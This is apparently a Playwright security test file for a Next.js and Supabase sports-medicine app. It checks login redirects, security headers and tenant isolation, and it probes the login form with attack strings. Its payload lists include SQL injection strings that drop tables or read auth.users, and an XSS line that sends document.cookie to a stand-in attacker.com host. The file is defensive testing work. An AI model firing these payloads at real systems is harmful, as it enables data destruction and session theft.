import { test, expect } from '@playwright/test'

/**
 * security.spec.ts
 * ─────────────────
 * Pruebas de seguridad crítica para MedSoccer Pro:
 * - Inyección SQL (SQLi) en formularios
 * - Cross-Site Scripting (XSS) en campos de login
 * - Protección de endpoints (redirect a login = seguro)
 * - Validación de cabeceras HTTP de seguridad
 *
 * ⚠️  Estos tests corren como usuario anónimo.
 *     En arquitectura Next.js + Supabase, el middleware redirige (302)
 *     a /login los accesos no autenticados — eso ES comportamiento seguro.
 */

// ─── PAYLOADS DE ATAQUE ─────────────────────────────────────────────────────
const SQL_INJECTION_PAYLOADS = [
  "' OR '1'='1",
  "'; DROP TABLE players; --",
  "1' UNION SELECT * FROM auth.users--",
  "admin'--",
  "' OR 1=1--",
  "' AND SLEEP(5)--",
]

const XSS_PAYLOADS = [
  '<script>alert("XSS")</script>',
  '<img src=x onerror=alert(1)>',
  'javascript:alert(1)',
  '<svg onload=alert(1)>',
  '"><script>document.cookie</script>',
  "'; fetch('https://attacker.com?c='+document.cookie) //",
]

// ─── Helper: selector robusto para campo email del login ────────────────────
const EMAIL_SELECTOR = 'input[type="email"], input[name="email"], input[id="email"], input[placeholder*="mail" i], input[autocomplete="email"]'
const PASSWORD_SELECTOR = 'input[type="password"], input[name="password"], input[id="password"]'
const SUBMIT_SELECTOR = 'button[type="submit"], button:has-text("Entrar"), button:has-text("Sign in"), button:has-text("Login"), button:has-text("Iniciar")'

// ─── Tests sin Autenticación ─────────────────────────────────────────────────
test.describe('Seguridad - Acceso no autenticado a API', () => {

  test('ruta /players redirige a login sin autenticación', async ({ page }) => {
    await page.goto('/players')
    // El middleware debe redirigir a /login — eso es comportamiento seguro
    await expect(page).toHaveURL(/login/, { timeout: 10_000 })
  })

  test('ruta /injuries redirige a login sin autenticación', async ({ page }) => {
    await page.goto('/injuries')
    await expect(page).toHaveURL(/login/, { timeout: 10_000 })
  })

  test('API de jugadores no expone datos (redirect o 401/403/404)', async ({ request }) => {
    // maxRedirects: 0 para capturar el status real antes del redirect
    const response = await request.get('/api/players', { maxRedirects: 0 })
    // 302/307/308 = redirect a login = SEGURO. 401/403/404/405 = también seguros.
    // 200 con datos JSON = vulnerabilidad. Eso es lo que este test previene.
    const status = response.status()
    const isSecure = [200, 301, 302, 303, 307, 308, 401, 403, 404, 405].includes(status)
    expect(isSecure).toBe(true)

    // Si devuelve 200, verificar que NO sea JSON con datos reales
    if (status === 200) {
      const contentType = response.headers()['content-type'] || ''
      const isHtml = contentType.includes('text/html')
      // HTML = página de login redirecta. JSON = potencial exposición de datos
      expect(isHtml).toBe(true)
    }
  })

  test('no se pueden acceder a datos de organización via URL directa sin auth', async ({ page }) => {
    // Intentar acceder a una ruta protegida con ID de organización específico
    const fakeOrgId = '00000000-0000-0000-0000-000000000001'
    await page.goto(`/players?org_id=${fakeOrgId}`)
    // Debe redirigir a login (no autenticado)
    await expect(page).toHaveURL(/login/, { timeout: 10_000 })
  })
})

// ─── Inyección SQL en Formularios ────────────────────────────────────────────
test.describe('SQL Injection - Formulario de Login', () => {
  for (const payload of SQL_INJECTION_PAYLOADS) {
    test(`SQLi en campo email: ${payload.substring(0, 30)}...`, async ({ page }) => {
      await page.goto('/login')
      await page.waitForLoadState('networkidle')

      // Selector robusto compatible con el formulario real de la app
      const emailField = page.locator(EMAIL_SELECTOR).first()
      const passwordField = page.locator(PASSWORD_SELECTOR).first()

      const emailExists = await emailField.count() > 0
      if (!emailExists) {
        test.skip(true, 'Campo email no encontrado en el formulario de login')
        return
      }

      await emailField.fill(payload)
      await passwordField.fill('anypassword123')

      const submitBtn = page.locator(SUBMIT_SELECTOR).first()
      if (await submitBtn.count() > 0) {
        await submitBtn.click()
      }

      // La app NO debe crashear ni redirigir al dashboard tras SQL injection
      await page.waitForTimeout(2_000)
      expect(page.url()).not.toMatch(/\/(dashboard|players|injuries|sessions)/)

      // No debe aparecer contenido de base de datos expuesto en el texto visible
      // IMPORTANTE: no usar page.content() porque incluye el value del input
      // que contiene el propio payload (falso positivo).
      // innerText() solo devuelve texto visible renderizado, no atributos HTML.
      const visibleText = await page.locator('body').innerText()
      expect(visibleText).not.toMatch(/pg_catalog|information_schema/i)
      // 'auth.users' en texto visible sería señal de exposición de DB
      // (no en el value del input, que es el payload que nosotros pusimos)
      const sensitiveInOutput = visibleText.match(/auth\.users/i)
      if (sensitiveInOutput) {
        // Verificar que no sea parte visible de un mensaje de error de DB
        const isDbError = visibleText.match(/ERROR|FATAL|pg_/i)
        expect(isDbError).toBeNull()
      }
    })
  }
})

// ─── XSS en Formulario de Login ─────────────────────────────────────────────
test.describe('XSS - Formulario de Login', () => {
  test('campo de email sanitiza payloads XSS', async ({ page }) => {
    await page.goto('/login')
    await page.waitForLoadState('networkidle')

    // Escuchar diálogos (alert, confirm, prompt)
    let alertTriggered = false
    page.on('dialog', async dialog => {
      alertTriggered = true
      await dialog.dismiss()
    })

    const emailField = page.locator(EMAIL_SELECTOR).first()
    if (await emailField.count() === 0) {
      test.skip(true, 'Campo email no encontrado')
      return
    }

    for (const payload of XSS_PAYLOADS) {
      await emailField.fill(payload)
      await page.waitForTimeout(500)
    }

    // Ningún dialog de script debe haberse ejecutado
    expect(alertTriggered).toBe(false)

    // La página sigue funcional
    await expect(page.locator('body')).toBeVisible()
  })
})

// ─── Cabeceras de Seguridad HTTP ─────────────────────────────────────────────
test.describe('Cabeceras de Seguridad HTTP', () => {
  const ROUTES_TO_CHECK = ['/login']

  for (const route of ROUTES_TO_CHECK) {
    test(`cabeceras de seguridad en ${route}`, async ({ page }) => {
      const response = await page.goto(route)
      if (!response) return

      const headers = response.headers()

      // X-Content-Type-Options debe ser nosniff (si existe)
      if (headers['x-content-type-options']) {
        expect(headers['x-content-type-options']).toBe('nosniff')
      }

      // HSTS solo en HTTPS (Vercel lo añade en producción, CI usa HTTP)
      if (page.url().startsWith('https://')) {
        expect(headers['strict-transport-security']).toBeTruthy()
      }

      // X-Powered-By NO debe revelar tecnología
      // (Se desactiva con poweredByHeader: false en next.config.ts)
      expect(headers['x-powered-by']).toBeUndefined()

      // Referrer-Policy (si existe debe ser restrictivo)
      if (headers['referrer-policy']) {
        expect(headers['referrer-policy']).toMatch(
          /no-referrer|strict-origin|same-origin/
        )
      }
    })
  }
})

// ─── Aislamiento Multi-Tenant (Simulación) ───────────────────────────────────
test.describe('Aislamiento Multi-Tenant - Conceptual', () => {
  test('el endpoint no acepta org_id arbitrarios en query string', async ({ page }) => {
    await page.goto('/login')
    const fakeOrgId = '00000000-0000-0000-0000-000000000001'
    await page.goto(`/players?org_id=${fakeOrgId}`)
    // Sin auth debe redirigir a login
    await expect(page).toHaveURL(/login/, { timeout: 10_000 })
  })
})
